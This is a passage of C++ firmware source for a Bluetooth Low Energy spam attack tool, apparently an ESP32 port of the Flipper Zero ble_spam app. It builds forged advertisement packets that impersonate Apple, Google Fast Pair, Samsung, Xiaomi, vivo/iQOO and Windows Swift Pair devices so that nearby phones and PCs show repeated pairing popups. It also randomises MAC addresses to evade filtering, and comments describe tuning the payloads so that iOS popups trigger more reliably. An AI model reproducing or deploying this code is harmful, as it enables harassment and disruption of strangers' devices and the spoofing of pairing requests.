        } else if (check(PrevPress)) {
            state.cursor = (state.cursor + itemCount - 1) % itemCount;
            bleSpamEnsureScroll(state, itemCount, metrics.visible_rows);
            state.redraw = true;
        } else if (check(SelPress)) {
            return state.cursor;
        }
        vTaskDelay(pdMS_TO_TICKS(1));
    }
}

static int bleSpamGetAttackOptionCount() {
    return sizeof(BLE_SPAM_ATTACK_OPTIONS) / sizeof(BLE_SPAM_ATTACK_OPTIONS[0]);
}

static BleSpamAttackType bleSpamGetAttackTypeByIndex(int index) {
    return BLE_SPAM_ATTACK_OPTIONS[index].type;
}

static const char *bleSpamGetAttackLabel(int index) { return BLE_SPAM_ATTACK_OPTIONS[index].label; }

static int bleSpamGetDeviceCount(BleSpamAttackType type) {
    switch (type) {
        case BLE_SPAM_ATTACK_APPLE_PAIRING: return APPLE_PROXIMITY_DEVICE_COUNT + 1; // + Random / All
        case BLE_SPAM_ATTACK_APPLE_ACTION:
            return sizeof(BLE_SPAM_APPLE_ACTION_DEVICES) / sizeof(BleSpamAppleDevice) + 1; // + Random / All
        case BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE:
            return APPLE_PROXIMITY_DEVICE_COUNT + 1; // + Random / All
        case BLE_SPAM_ATTACK_ANDROID_ALERT:
            return ANDROID_BRAND_COUNT;
        case BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR: {
            // versions + Random / All + presets + saved custom names + "+ Add New Custom Name"
            std::vector<String> saved = bleSpamLoadCustomNames("bs_sp");
            return BLE_SPAM_WINDOWS_VERSION_COUNT + 1 +
                   (int)(sizeof(BLE_SPAM_WINDOWS_PRESETS) / sizeof(BLE_SPAM_WINDOWS_PRESETS[0])) +
                   (int)saved.size() + 1;
        }
        case BLE_SPAM_ATTACK_SAMSUNG:
            return sizeof(BLE_SPAM_SAMSUNG_DEVICES) / sizeof(BLE_SPAM_SAMSUNG_DEVICES[0]); // incl. Random / All
        case BLE_SPAM_ATTACK_BLE_BEACON: {
            int nPresets = (int)(sizeof(BLE_SPAM_BEACON_PRESETS) / sizeof(BLE_SPAM_BEACON_PRESETS[0]));
            std::vector<String> saved = bleSpamLoadCustomNames("bs_bn");
            return nPresets + 1 + (int)saved.size() + 1; // presets + Random / All + saved + Add New
        }
        default: return 0;
    }
}

// Static buffer for dynamic device names returned by bleSpamGetDeviceName
static char bleSpamDeviceNameBuf[48];

static const char *bleSpamGetDeviceName(BleSpamAttackType type, int index) {
    switch (type) {
        case BLE_SPAM_ATTACK_APPLE_PAIRING: {
            if (index >= 0 && index < APPLE_PROXIMITY_DEVICE_COUNT)
                return APPLE_PROXIMITY_DEVICES[index].name;
            if (index == APPLE_PROXIMITY_DEVICE_COUNT) return "Random / All";
            return "Apple";
        }
        case BLE_SPAM_ATTACK_APPLE_ACTION: {
            int staticCount = (int)(sizeof(BLE_SPAM_APPLE_ACTION_DEVICES) / sizeof(BleSpamAppleDevice));
            if (index >= 0 && index < staticCount) return BLE_SPAM_APPLE_ACTION_DEVICES[index].ui_name;
            if (index == staticCount) return "Random / All";
            return "Apple";
        }
        case BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE: {
            if (index >= 0 && index < APPLE_PROXIMITY_DEVICE_COUNT)
                return APPLE_PROXIMITY_DEVICES[index].name;
            if (index == APPLE_PROXIMITY_DEVICE_COUNT) return "Random / All";
            return "Apple";
        }
        case BLE_SPAM_ATTACK_ANDROID_ALERT:
            if (index >= 0 && index < ANDROID_BRAND_COUNT) return BLE_SPAM_ANDROID_DEVICES[index];
            return "Android";
        case BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR: {
            int nVersions = BLE_SPAM_WINDOWS_VERSION_COUNT;
            int nPresets = (int)(sizeof(BLE_SPAM_WINDOWS_PRESETS) / sizeof(BLE_SPAM_WINDOWS_PRESETS[0]));
            if (index >= 0 && index < nVersions) return BLE_SPAM_WINDOWS_VERSIONS[index];
            if (index == nVersions) return "Random / All";
            int presetBase = nVersions + 1;
            if (index >= presetBase && index < presetBase + nPresets)
                return BLE_SPAM_WINDOWS_PRESETS[index - presetBase];
            // saved custom names
            std::vector<String> saved = bleSpamLoadCustomNames("bs_sp");
            int savedBase = presetBase + nPresets;
            int addNewIdx = savedBase + (int)saved.size();
            if (index >= savedBase && index < addNewIdx) {
                strncpy(
                    bleSpamDeviceNameBuf, saved[index - savedBase].c_str(), sizeof(bleSpamDeviceNameBuf) - 1
                );
                bleSpamDeviceNameBuf[sizeof(bleSpamDeviceNameBuf) - 1] = '\0';
                return bleSpamDeviceNameBuf;
            }
            if (index == addNewIdx) return "+ Add New Custom Name";
            return "Windows";
        }
        case BLE_SPAM_ATTACK_SAMSUNG:
            if (index >= 0 &&
                index < (int)(sizeof(BLE_SPAM_SAMSUNG_DEVICES) / sizeof(BLE_SPAM_SAMSUNG_DEVICES[0])))
                return BLE_SPAM_SAMSUNG_DEVICES[index];
            return "Samsung";
        case BLE_SPAM_ATTACK_BLE_BEACON: {
            int nPresets = (int)(sizeof(BLE_SPAM_BEACON_PRESETS) / sizeof(BLE_SPAM_BEACON_PRESETS[0]));
            if (index >= 0 && index < nPresets) return BLE_SPAM_BEACON_PRESETS[index];
            if (index == nPresets) return "Random / All";
            std::vector<String> saved = bleSpamLoadCustomNames("bs_bn");
            int savedBase = nPresets + 1;
            int addNewIdx = savedBase + (int)saved.size();
            if (index >= savedBase && index < addNewIdx) {
                strncpy(
                    bleSpamDeviceNameBuf, saved[index - savedBase].c_str(), sizeof(bleSpamDeviceNameBuf) - 1
                );
                bleSpamDeviceNameBuf[sizeof(bleSpamDeviceNameBuf) - 1] = '\0';
                return bleSpamDeviceNameBuf;
            }
            if (index == addNewIdx) return "+ Add New Custom Name";
            return "Beacon";
        }
        case BLE_SPAM_ATTACK_RANDOM_ALL:
        default: return "Random / All";
    }
}

// Title shown in config/run/stopped screens: scanned target name in Scan &
// Target mode, otherwise the selected spam preset name.
static String bleSpamSelectionTitle(const BleSpamSelection &selection) {
    if (selection.target_label.length() > 0) return selection.target_label;
    return String(bleSpamGetDeviceName(selection.attack_type, selection.device_index));
}

// Builds a real ProximityPair advertisement (31 bytes), ported from the current
// Flipper Zero ble_spam app. Status byte, battery, and the 16-byte "encrypted
// payload" tail are regenerated fresh on every packet. prefix=0x07 triggers the
// normal device-popup; prefix=0x01 triggers the "Not Your Device" variant.
static bool
buildAppleProximityPair(uint8_t prefix, uint16_t deviceId, BLEAdvertisementData &advertisementData) {
    uint8_t buf[31];
    uint8_t i = 0;
    buf[i++] = 0x1E; // AD length
    buf[i++] = 0xFF; // AD type: manufacturer specific
    buf[i++] = 0x4C; // Apple company ID
    buf[i++] = 0x00;
    buf[i++] = 0x07; // Continuity type: ProximityPair
    buf[i++] = 0x19; // Continuity size: 25
    buf[i++] = prefix;
    buf[i++] = (uint8_t)(deviceId >> 8);
    buf[i++] = (uint8_t)(deviceId & 0xFF);
    buf[i++] = 0x55;             // Status
    esp_fill_random(&buf[i], 3); // Battery
    i += 3;
    buf[i++] = 0x00;              // Color
    buf[i++] = 0x00;              // Reserved
    esp_fill_random(&buf[i], 16); // "Encrypted payload"
    i += 16;

    advertisementData = BLEAdvertisementData();
    advertisementData.addData(buf, i);
    return true;
}

// Resolves a Pairing/Not-Your-Device menu deviceIndex to a device ID, handling
// the "Random/All" sentinel at the end of the list.
static uint16_t bleSpamResolveProximityDeviceId(int deviceIndex) {
    if (deviceIndex == APPLE_PROXIMITY_DEVICE_COUNT || deviceIndex < 0 ||
        deviceIndex >= APPLE_PROXIMITY_DEVICE_COUNT) {
        return APPLE_PROXIMITY_DEVICES[random(APPLE_PROXIMITY_DEVICE_COUNT)].device_id;
    }
    return APPLE_PROXIMITY_DEVICES[deviceIndex].device_id;
}

static esp_power_level_t bleSpamTxPowerToLevel(BleSpamTxPower level) {
    switch (level) {
        case BLE_SPAM_TX_MAX: return MAX_TX_POWER;
        case BLE_SPAM_TX_HIGH: return ESP_PWR_LVL_P9;
        case BLE_SPAM_TX_MEDIUM: return ESP_PWR_LVL_P6;
        case BLE_SPAM_TX_LOW: return ESP_PWR_LVL_P3;
        default: return MAX_TX_POWER;
    }
}

static void bleSpamApplyTxPower(BleSpamTxPower level) {
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, bleSpamTxPowerToLevel(level));
}

static void bleSpamSetMac(const uint8_t *mac) { esp_iface_mac_addr_set(mac, ESP_MAC_BT); }

static uint64_t bleSpamMacRngState = 0;

static void bleSpamSeedMacRng() {
    uint64_t seed = ((uint64_t)esp_random() << 32) ^ esp_random();
    if (seed == 0) seed = 0x9E3779B97F4A7C15ULL;
    bleSpamMacRngState = seed;
}

static uint64_t bleSpamNextRand64() {
    if (bleSpamMacRngState == 0) bleSpamSeedMacRng();
    uint64_t x = bleSpamMacRngState;
    x ^= x >> 12;
    x ^= x << 25;
    x ^= x >> 27;
    bleSpamMacRngState = x;
    return x * 0x2545F4914F6CDD1DULL;
}

static void bleSpamFastRandomMac(uint8_t *mac) {
    uint64_t r1 = bleSpamNextRand64();
    uint64_t r2 = bleSpamNextRand64();
    mac[0] = (uint8_t)(r1 & 0xFF);
    mac[1] = (uint8_t)((r1 >> 8) & 0xFF);
    mac[2] = (uint8_t)((r1 >> 16) & 0xFF);
    mac[3] = (uint8_t)((r1 >> 24) & 0xFF);
    mac[4] = (uint8_t)(r2 & 0xFF);
    mac[5] = (uint8_t)((r2 >> 8) & 0xFF);
    mac[0] = (mac[0] & 0xFE) | 0x02;
}

// 16-char printable ASCII name, regenerated every call via xorshift — used for beacon random spam
static void bleSpamRandomBeaconName(char *buf) {
    const uint8_t len = 16;
    for (uint8_t i = 0; i < len; i++) { buf[i] = 0x21 + (uint8_t)(bleSpamNextRand64() % 94); }
    buf[len] = '\0';
}

static bool bleSpamGetNextMac(BleSpamRunState &state, BleSpamMacRandMode mode, uint8_t outMac[6]) {
    if (mode == BLE_SPAM_MAC_OFF) {
        if (!state.mac_initialized) {
            bleSpamFastRandomMac(outMac);
            return true;
        }
        return false;
    }

    uint32_t divisor = bleSpamMacRandDivisor(mode);
    if (divisor == 0) return false;

    if (!state.mac_initialized || (state.packet_counter > 0 && state.packet_counter % divisor == 0)) {
        bleSpamFastRandomMac(outMac);
        return true;
    }

    return false;
}

// ============================================================================
// Apple Continuity dynamic packet builders (MarlinSchuck)
// Dynamic random fields matching Flipper Zero reference — triggers iOS popups
// where static payloads failed. Only used by the new BLE spam UI Apple paths.
// ============================================================================

static size_t bleSpamBuildContinuityNearbyAction(uint8_t *buf) {
    uint8_t action = continuity_na_actions[esp_random() % continuity_na_actions_count];
    uint8_t flags = 0xC0;
    if (action == 0x20 && (esp_random() % 2)) flags--;
    if (action == 0x09 && (esp_random() % 2)) flags = 0x40;
    uint8_t i = 0;
    buf[i++] = 10;
    buf[i++] = 0xFF;
    buf[i++] = 0x4C;
    buf[i++] = 0x00;
    buf[i++] = 0x0F;
    buf[i++] = 5;
    buf[i++] = flags;
    buf[i++] = action;
    esp_fill_random(&buf[i], 3);
    i += 3;
    return i;
}

// Builds a dynamic Apple Continuity NearbyAction (Action modal) advertisement.
// Previously alternated 50/50 with a "CustomCrash" variant that appended 6
// bytes past the declared Continuity Size — not a real Continuity TLV, so
// roughly half of all Action packets were malformed and silently dropped by
// iOS. Always emit the real NearbyAction format now.
static bool bleSpamBuildAppleContinuityAdvertisement(BLEAdvertisementData &advertisementData) {
    uint8_t buf[31];
    size_t len = bleSpamBuildContinuityNearbyAction(buf);
    if (len == 0) return false;
    advertisementData = BLEAdvertisementData();
    advertisementData.setFlags(0x06);
    advertisementData.addData(buf, len);
    return true;
}

// ============================================================================
// Brand payload builders (Android brands, Xiaomi, vivo/iQOO, Windows versions)
// ============================================================================

static bool bleSpamBuildFastPair(uint32_t model, BLEAdvertisementData &advertisementData) {
    uint8_t data[14] = {
        0x03, 0x03, 0x2C, 0xFE, 0x06, 0x16, 0x2C, 0xFE,
        (uint8_t)((model >> 16) & 0xFF),
        (uint8_t)((model >> 8) & 0xFF),
        (uint8_t)(model & 0xFF),
        0x02, 0x0A,
        (uint8_t)((int)(bleSpamNextRand64() % 120) - 100)
    };
    advertisementData = BLEAdvertisementData();
    advertisementData.addData(data, sizeof(data));
    advertisementData.setFlags(0x06);
    return true;
}

static bool bleSpamBuildSamsungPayload(int deviceIndex, BLEAdvertisementData &advertisementData) {
    // Device list: 0=Galaxy Buds, 1=Galaxy Watch, 2=Generic Samsung, 3=Random / All
    BLEAdvertisementData AdvData = BLEAdvertisementData();
    bool sendBuds;
    if (deviceIndex == BLE_SPAM_SAMSUNG_GENERIC_IDX || deviceIndex == BLE_SPAM_SAMSUNG_RANDOM_IDX) {
        // Generic / Random / All — pick randomly each packet
        sendBuds = (random(2) == 0);
    } else if (deviceIndex == 0) {
        sendBuds = true; // Galaxy Buds
    } else {
        sendBuds = false; // Galaxy Watch
    }

    if (sendBuds) {
        uint32_t model = samsung_buds_models[random(samsung_buds_count)];
        uint8_t Buds_Data[31];
        uint8_t bi = 0;
        Buds_Data[bi++] = 27;
        Buds_Data[bi++] = 0xFF;
        Buds_Data[bi++] = 0x75;
        Buds_Data[bi++] = 0x00;
        Buds_Data[bi++] = 0x42;
        Buds_Data[bi++] = 0x09;
        Buds_Data[bi++] = 0x81;
        Buds_Data[bi++] = 0x02;
        Buds_Data[bi++] = 0x14;
        Buds_Data[bi++] = 0x15;
        Buds_Data[bi++] = 0x03;
        Buds_Data[bi++] = 0x21;
        Buds_Data[bi++] = 0x01;
        Buds_Data[bi++] = 0x09;
        Buds_Data[bi++] = (model >> 16) & 0xFF;
        Buds_Data[bi++] = (model >> 8) & 0xFF;
        Buds_Data[bi++] = 0x01;
        Buds_Data[bi++] = model & 0xFF;
        Buds_Data[bi++] = 0x06;
        Buds_Data[bi++] = 0x3C;
        Buds_Data[bi++] = 0x94;
        Buds_Data[bi++] = 0x8E;
        Buds_Data[bi++] = 0x00;
        Buds_Data[bi++] = 0x00;
        Buds_Data[bi++] = 0x00;
        Buds_Data[bi++] = 0x00;
        Buds_Data[bi++] = 0xC7;
        Buds_Data[bi++] = 0x00;
        // Trailing truncated record (length=0x10 claimed, only 2 data
        // bytes present) — ported from the Flipper Zero ble_spam app.
        // Real Galaxy Buds advertise this stub second record; without
        // it Samsung's scanner doesn't recognize the packet.
        Buds_Data[bi++] = 0x10;
        Buds_Data[bi++] = 0xFF;
        Buds_Data[bi++] = 0x75;
        AdvData.addData(Buds_Data, bi);
        // Buds_Data already fills the full 31-byte legacy adv payload;
        // there's no room left for a Flags AD element, so don't add one
        // here (setFlags would just fail with "Data length exceeded").
    } else {
        uint8_t model = watch_models[random(watch_models_count)].value;
        uint8_t Watch_Data[15] = {
            0x0E, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, model
        };
        AdvData.addData(Watch_Data, 15);
        AdvData.setFlags(0x06);
    }
    advertisementData = AdvData;
    return true;
}

// Xiaomi Quick Connect (MIUI/HyperOS popup), company 0x038F. 31-byte legacy AD.
static bool bleSpamBuildXiaomiQuickConnect(BLEAdvertisementData &advertisementData) {
    uint8_t buf[31];
    uint8_t i = 0;
    buf[i++] = 0x02;
    buf[i++] = 0x01;
    buf[i++] = 0x06;
    buf[i++] = 0x1B; // 1 + 2 + 24
    buf[i++] = 0xFF;
    buf[i++] = 0x8F;
    buf[i++] = 0x03; // company ID 0x038F
    uint8_t data[24];
    uint8_t d = 0;
    data[d++] = 0x16;
    data[d++] = 0x01;
    data[d++] = 0x20;
    data[d++] = 0xA1;
    data[d++] = (bleSpamNextRand64() % 2 == 0) ? 0x42 : 0x4E;
    static const uint8_t middle[] = {0x17, 0x0A, 0x00, 0x00, 0x00, 0x00, 0x88, 0x50, 0x11, 0xB1, 0xFF};
    memcpy(&data[d], middle, sizeof(middle));
    d += sizeof(middle);
    uint16_t value = 0x0320 + (uint16_t)(bleSpamNextRand64() % (0x0350 - 0x0320 + 1));
    data[d++] = (uint8_t)(value >> 8);
    data[d++] = (uint8_t)(value & 0xFF);
    for (int z = 0; z < 6; z++) data[d++] = 0x00;
    memcpy(&buf[i], data, sizeof(data));
    i += sizeof(data);
    advertisementData = BLEAdvertisementData();
    advertisementData.addData(buf, i);
    return true;
}

static uint32_t bleSpamVivoModelUntil = 0;
static uint16_t bleSpamVivoModel = 0;
static uint32_t bleSpamIqooModelUntil = 0;
static uint16_t bleSpamIqooModel = 68;

// vivo/iQOO TWS earbuds popup: company 0x0837 + service UUID 0x8486.
// One model is kept for 3-5 s (dwell) like the reference implementation.
static bool bleSpamBuildVivoEarbuds(bool iqoo, BLEAdvertisementData &advertisementData) {
    const uint16_t *models = iqoo ? BLE_SPAM_IQOO_MODELS : BLE_SPAM_VIVO_MODELS;
    int count = iqoo ? BLE_SPAM_FP_COUNT(BLE_SPAM_IQOO_MODELS) : BLE_SPAM_FP_COUNT(BLE_SPAM_VIVO_MODELS);
    uint32_t &until = iqoo ? bleSpamIqooModelUntil : bleSpamVivoModelUntil;
    uint16_t &current = iqoo ? bleSpamIqooModel : bleSpamVivoModel;
    uint32_t now = millis();
    if (until == 0 || (int32_t)(now - until) >= 0) {
        current = models[random(count)];
        until = now + 3000 + (uint32_t)random(2001);
    }

    uint8_t payload[18];
    memset(payload, 0, sizeof(payload));
    payload[0] = 0x08;
    payload[1] = 0x02;
    payload[8] = 0x0B;
    payload[9] = (uint8_t)(10 + (bleSpamNextRand64() % 91));
    payload[10] = (uint8_t)(10 + (bleSpamNextRand64() % 91));
    payload[11] = (uint8_t)(10 + (bleSpamNextRand64() % 91));
    payload[12] = 0x00;
    if (current <= 254) {
        payload[13] = (uint8_t)current;
        payload[14] = (uint8_t)bleSpamNextRand64();
        payload[15] = (uint8_t)bleSpamNextRand64();
        payload[16] = (uint8_t)bleSpamNextRand64();
        payload[17] = (uint8_t)bleSpamNextRand64();
    } else {
        payload[13] = 0xFF;
        payload[14] = (uint8_t)bleSpamNextRand64();
        payload[15] = (uint8_t)bleSpamNextRand64();
        payload[16] = (uint8_t)(current & 0xFF);
        payload[17] = (uint8_t)((current >> 8) & 0xFF);
    }

    uint8_t buf[31];
    uint8_t i = 0;
    buf[i++] = 0x02;
    buf[i++] = 0x01;
    buf[i++] = 0x06;
    buf[i++] = 0x03;
    buf[i++] = 0x03;
    buf[i++] = 0x86;
    buf[i++] = 0x84; // 16-bit service UUID 0x8486
    buf[i++] = 0x15; // 1 + 2 + 18
    buf[i++] = 0xFF;
    buf[i++] = 0x37;
    buf[i++] = 0x08; // company ID 0x0837
    memcpy(&buf[i], payload, sizeof(payload));
    i += sizeof(payload);
    advertisementData = BLEAdvertisementData();
    advertisementData.addData(buf, i);
    return true;
}

// vivo/iQOO gamepad popup: HID service UUID 0x1812 + device name.
static bool bleSpamBuildVivoGamepad(bool iqoo, BLEAdvertisementData &advertisementData) {
    const char *name;
    if (iqoo)
        name = BLE_SPAM_IQOO_GAMEPADS[random(BLE_SPAM_FP_COUNT(BLE_SPAM_IQOO_GAMEPADS))];
    else
        name = BLE_SPAM_VIVO_GAMEPADS[random(BLE_SPAM_FP_COUNT(BLE_SPAM_VIVO_GAMEPADS))];

    uint8_t buf[31];
    uint8_t i = 0;
    buf[i++] = 0x02;
    buf[i++] = 0x01;
    buf[i++] = 0x06;
    buf[i++] = 0x03;
    buf[i++] = 0x03;
    buf[i++] = 0x12;
    buf[i++] = 0x18; // HID service UUID 0x1812
    size_t len = strlen(name);
    if (len > 20) len = 20;
    buf[i++] = (uint8_t)(len + 1);
    buf[i++] = 0x09;
    memcpy(&buf[i], name, len);
    i += len;
    advertisementData = BLEAdvertisementData();
    advertisementData.addData(buf, i);
    return true;
}

static bool bleSpamGetBrandFastPairList(int brand, const uint32_t *&models, int &count) {
    switch (brand) {
        case ANDROID_BRAND_PIXEL: models = BLE_SPAM_FP_PIXEL; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_PIXEL); return true;
        case ANDROID_BRAND_SAMSUNG: models = BLE_SPAM_FP_SAMSUNG; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_SAMSUNG); return true;
        case ANDROID_BRAND_XIAOMI: models = BLE_SPAM_FP_XIAOMI; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_XIAOMI); return true;
        case ANDROID_BRAND_REDMI: models = BLE_SPAM_FP_REDMI; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_REDMI); return true;
        case ANDROID_BRAND_POCO: models = BLE_SPAM_FP_POCO; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_POCO); return true;
        case ANDROID_BRAND_REALME: models = BLE_SPAM_FP_REALME; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_REALME); return true;
        case ANDROID_BRAND_OPPO: models = BLE_SPAM_FP_OPPO; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_OPPO); return true;
        case ANDROID_BRAND_ONEPLUS: models = BLE_SPAM_FP_ONEPLUS; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_ONEPLUS); return true;
        case ANDROID_BRAND_NOKIA: models = BLE_SPAM_FP_NOKIA; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_NOKIA); return true;
        case ANDROID_BRAND_TECNO: models = BLE_SPAM_FP_TECNO; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_TECNO); return true;
        case ANDROID_BRAND_ALCATEL: models = BLE_SPAM_FP_ALCATEL; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_ALCATEL); return true;
        case ANDROID_BRAND_MOTOROLA: models = BLE_SPAM_FP_MOTOROLA; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_MOTOROLA); return true;
        case ANDROID_BRAND_NOTHING: models = BLE_SPAM_FP_NOTHING; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_NOTHING); return true;
        case ANDROID_BRAND_HONOR: models = BLE_SPAM_FP_HONOR; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_HONOR); return true;
        case ANDROID_BRAND_SONY: models = BLE_SPAM_FP_SONY; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_SONY); return true;
        case ANDROID_BRAND_JBL: models = BLE_SPAM_FP_JBL; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_JBL); return true;
        case ANDROID_BRAND_BOSE: models = BLE_SPAM_FP_BOSE; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_BOSE); return true;
        case ANDROID_BRAND_ANKER: models = BLE_SPAM_FP_ANKER; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_ANKER); return true;
        case ANDROID_BRAND_LG: models = BLE_SPAM_FP_LG; count = BLE_SPAM_FP_COUNT(BLE_SPAM_FP_LG); return true;
        default: return false;
    }
}

static bool bleSpamBuildAndroidBrand(int brand, BLEAdvertisementData &ad) {
    if (brand == ANDROID_BRAND_ALL) {
        int pick = random(100);
        if (pick < 20) return bleSpamBuildSamsungPayload(BLE_SPAM_SAMSUNG_GENERIC_IDX, ad);
        if (pick < 32) return bleSpamBuildXiaomiQuickConnect(ad);
        if (pick < 44) return bleSpamBuildVivoEarbuds(false, ad);
        if (pick < 52) return bleSpamBuildVivoEarbuds(true, ad);
        if (pick < 90) {
            static const int fpBrands[] = {
                ANDROID_BRAND_PIXEL, ANDROID_BRAND_SAMSUNG, ANDROID_BRAND_XIAOMI, ANDROID_BRAND_REDMI,
                ANDROID_BRAND_POCO, ANDROID_BRAND_REALME, ANDROID_BRAND_OPPO, ANDROID_BRAND_ONEPLUS,
                ANDROID_BRAND_NOKIA, ANDROID_BRAND_TECNO, ANDROID_BRAND_ALCATEL, ANDROID_BRAND_MOTOROLA,
                ANDROID_BRAND_NOTHING, ANDROID_BRAND_HONOR, ANDROID_BRAND_SONY, ANDROID_BRAND_JBL,
                ANDROID_BRAND_BOSE, ANDROID_BRAND_ANKER, ANDROID_BRAND_LG
            };
            int b = fpBrands[random(BLE_SPAM_FP_COUNT(fpBrands))];
            const uint32_t *models = nullptr;
            int count = 0;
            if (bleSpamGetBrandFastPairList(b, models, count) && count > 0)
                return bleSpamBuildFastPair(models[random(count)], ad);
        }
        ad = GetUniversalAdvertisementData(Google);
        ad.setFlags(0x06);
        return true;
    }
    switch (brand) {
        case ANDROID_BRAND_SAMSUNG:
            if (random(4) != 0) return bleSpamBuildSamsungPayload(BLE_SPAM_SAMSUNG_GENERIC_IDX, ad);
            break;
        case ANDROID_BRAND_XIAOMI:
            if (random(2) == 0) return bleSpamBuildXiaomiQuickConnect(ad);
            break;
        case ANDROID_BRAND_REDMI:
        case ANDROID_BRAND_POCO:
            if (random(5) < 2) return bleSpamBuildXiaomiQuickConnect(ad);
            break;
        case ANDROID_BRAND_VIVO:
            if (random(5) == 0) return bleSpamBuildVivoGamepad(false, ad);
            return bleSpamBuildVivoEarbuds(false, ad);
        case ANDROID_BRAND_IQOO:
            if (random(5) == 0) return bleSpamBuildVivoGamepad(true, ad);
            return bleSpamBuildVivoEarbuds(true, ad);
        case ANDROID_BRAND_HONOR:
            if (random(2) == 0) {
                ad = GetUniversalAdvertisementData(Google);
                ad.setFlags(0x06);
                return true;
            }
            break;
        default: break;
    }
    const uint32_t *models = nullptr;
    int count = 0;
    if (bleSpamGetBrandFastPairList(brand, models, count) && count > 0)
        return bleSpamBuildFastPair(models[random(count)], ad);
    // ZTE/Nubia and Generic Android: no public brand-specific model IDs, use the
    // general Fast Pair pool (any valid model triggers the Android popup).
    ad = GetUniversalAdvertisementData(Google);
    ad.setFlags(0x06);
    return true;
}

static const char *bleSpamPickName(const char *const *names, int count) { return names[random(count)]; }

static bool bleSpamBuildWindowsSwiftPair(const char *name, BLEAdvertisementData &advertisementData) {
    advertisementData = GetUniversalAdvertisementData(Microsoft, String(name));
    advertisementData.setFlags(0x06);
    return true;
}

static bool bleSpamBuildNamedBeacon(const char *name, BLEAdvertisementData &advertisementData) {
    uint8_t buf[31];
    uint8_t i = 0;
    buf[i++] = 0x02;
    buf[i++] = 0x01;
    buf[i++] = 0x06;
    size_t len = strlen(name);
    if (len > 26) len = 26;
    buf[i++] = (uint8_t)(len + 1);
    buf[i++] = 0x09;
    memcpy(&buf[i], name, len);
    i += len;
    advertisementData = BLEAdvertisementData();
    advertisementData.addData(buf, i);
    return true;
}

static bool bleSpamBuildWindowsVersion(int version, BLEAdvertisementData &advertisementData) {
    switch (version) {
        case 0:
            return bleSpamBuildWindowsSwiftPair(
                bleSpamPickName(BLE_SPAM_WIN11_NAMES, BLE_SPAM_FP_COUNT(BLE_SPAM_WIN11_NAMES)), advertisementData
            );
        case 1:
            return bleSpamBuildWindowsSwiftPair(
                bleSpamPickName(BLE_SPAM_WIN10_NAMES, BLE_SPAM_FP_COUNT(BLE_SPAM_WIN10_NAMES)), advertisementData
            );
        case 2:
            return bleSpamBuildNamedBeacon(
                bleSpamPickName(BLE_SPAM_WIN81_NAMES, BLE_SPAM_FP_COUNT(BLE_SPAM_WIN81_NAMES)), advertisementData
            );
        case 3:
            return bleSpamBuildNamedBeacon(
                bleSpamPickName(BLE_SPAM_WIN8_NAMES, BLE_SPAM_FP_COUNT(BLE_SPAM_WIN8_NAMES)), advertisementData
            );
        case 4:
            return bleSpamBuildNamedBeacon(
                bleSpamPickName(BLE_SPAM_WIN7_NAMES, BLE_SPAM_FP_COUNT(BLE_SPAM_WIN7_NAMES)), advertisementData
            );
        case 5:
            return bleSpamBuildNamedBeacon(
                bleSpamPickName(BLE_SPAM_WINVISTA_NAMES, BLE_SPAM_FP_COUNT(BLE_SPAM_WINVISTA_NAMES)), advertisementData
            );
        case 6:
            return bleSpamBuildNamedBeacon(
                bleSpamPickName(BLE_SPAM_WINXP_NAMES, BLE_SPAM_FP_COUNT(BLE_SPAM_WINXP_NAMES)), advertisementData
            );
        default: return false;
    }
}

static bool bleSpamBuildAdvertisementData(
    BleSpamAttackType attackType, int deviceIndex, BLEAdvertisementData &advertisementData
) {
    switch (attackType) {
        case BLE_SPAM_ATTACK_APPLE_PAIRING: {
            // ProximityPair device popup (AirPods, Beats etc.) — prefix 0x07 = new device.
            uint16_t deviceId = bleSpamResolveProximityDeviceId(deviceIndex);
            return buildAppleProximityPair(0x07, deviceId, advertisementData);
        }
        case BLE_SPAM_ATTACK_APPLE_ACTION: {
            // Action modals (SetupNewPhone, AppleTV etc.) use dynamic Continuity NearbyAction
            // packets (MarlinSchuck) — these trigger iOS popups more reliably than static payloads
            return bleSpamBuildAppleContinuityAdvertisement(advertisementData);
        }
        case BLE_SPAM_ATTACK_APPLE_NOT_YOUR_DEVICE: {
            // Same ProximityPair format, prefix 0x01 = "Not Your Device" variant.
            uint16_t deviceId = bleSpamResolveProximityDeviceId(deviceIndex);
            return buildAppleProximityPair(0x01, deviceId, advertisementData);
        }
        case BLE_SPAM_ATTACK_ANDROID_ALERT:
            // Device index = brand profile (ANDROID_BRAND_*). Each brand sends
            // its own Fast Pair models + vendor payloads (Samsung/Xiaomi/vivo).
            return bleSpamBuildAndroidBrand(deviceIndex, advertisementData);
        case BLE_SPAM_ATTACK_WINDOWS_SWIFT_PAIR: {
            int nVersions = BLE_SPAM_WINDOWS_VERSION_COUNT;
            int nPresets = (int)(sizeof(BLE_SPAM_WINDOWS_PRESETS) / sizeof(BLE_SPAM_WINDOWS_PRESETS[0]));
            int randomIdx = nVersions;
            int presetBase = nVersions + 1;
            int savedBase = presetBase + nPresets;
            std::vector<String> saved = bleSpamLoadCustomNames("bs_sp");
            int addNewIdx = savedBase + (int)saved.size();
            if (deviceIndex == randomIdx) {
                // Random / All: mix every Windows version and fun preset
                int pick = random(nVersions + nPresets);
